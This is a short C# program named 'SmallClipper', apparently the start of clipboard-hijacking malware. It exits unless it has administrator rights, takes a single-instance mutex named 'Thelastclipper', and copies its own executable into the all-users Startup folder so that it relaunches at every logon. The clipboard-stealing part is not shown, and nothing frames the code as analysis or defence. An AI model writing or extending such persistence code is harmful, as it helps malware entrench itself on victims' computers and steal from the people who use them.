namespace SmallClipper;
using System.Security.Principal;
using System.Security.AccessControl;
using System.Threading;
using System;
using System.Diagnostics;
using System.IO;
class Program
{
    static void Main()
    {
        bool autorun = true;
        bool isAdmin = new WindowsPrincipal(WindowsIdentity.GetCurrent())
            .IsInRole(WindowsBuiltInRole.Administrator);
        if (isAdmin == false)
        {
            Environment.Exit(0);
        }
        var mutex = new System.Threading.Mutex(true, "Thelastclipper", out bool createdNew);
        if (!createdNew) return;
        if (autorun == true)
        {
            string self = Process.GetCurrentProcess().MainModule.FileName;
            string dest = Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup),
                Path.GetFileName(self)
            );
            File.Copy(self, dest, overwrite: true);
        }
    }
}